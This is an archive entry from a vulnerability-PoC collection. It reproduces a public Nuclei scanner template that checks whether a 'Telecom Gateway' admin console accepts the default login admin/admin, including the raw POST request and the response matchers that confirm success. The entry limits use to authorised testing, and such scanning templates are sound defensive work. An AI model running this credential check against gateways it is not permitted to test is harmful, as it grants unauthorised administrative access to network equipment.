---
title: 'telecom-gateway-default-login: Telecom Gateway - Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Telecom Gateway
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/telecom-gateway-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ECuBxbIjZKfeyhF8IVEU4SPrGvvP3Mk8soXS0V66iGtTgxueYXPn9aU04k_WeOOI7Kfyr2IaL3LZxOdJuy8xjXx1l5mr8ij_liC0pbA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/telecom-gateway-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=633efcb9ce71e4a84f164b67564c63deb1501414+34
- https://github.com/projectdiscovery/nuclei-templates
- https://router-network.com/telecom-router-login
- https://wiki.matrixcomsec.com/index.php?title=How_to_Default_IP_Address_And_Password_Of_Telecom_Products%3F
---

# telecom-gateway-default-login: Telecom Gateway - Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ECuBxbIjZKfeyhF8IVEU4SPrGvvP3Mk8soXS0V66iGtTgxueYXPn9aU04k_WeOOI7Kfyr2IaL3LZxOdJuy8xjXx1l5mr8ij_liC0pbA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Telecom Gateway
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Telecom Gateway default admin login credentials were successful.

## PoC

```yaml
id: telecom-gateway-default-login

info:
  name: Telecom Gateway - Default Admin Login
  author: ritikchaddha
  severity: high
  description: Telecom Gateway default admin login credentials were successful.
  metadata:
    max-request: 1
  tags: default-login,telecom,gateway,vuln

http:
  - raw:
      - |
        POST /manager/login.php HTTP/1.1
        Host: {{Hostname}}

        Name={{username}}&Pass={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin
    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<title>电信网关服务器管理后台</title>"
          - "index-shang.php"
          - "di.php"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a0048304602210080782655ba38730784d57708d13c57bbf254470dcd2e2704a43d13830a845fea02210096bccdad217b88adfbbe9d97c2d1e0f63bf24db39906a687f5733de57b33c9fc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_telecom-gateway-default-login-telecom-gateway-default-admin-login.yaml`](../../pocs/2025/2025_telecom-gateway-default-login-telecom-gateway-default-admin-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/telecom-gateway-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/commits?after=633efcb9ce71e4a84f164b67564c63deb1501414+34
- https://github.com/projectdiscovery/nuclei-templates
- https://router-network.com/telecom-router-login
- https://wiki.matrixcomsec.com/index.php?title=How_to_Default_IP_Address_And_Password_Of_Telecom_Products%3F
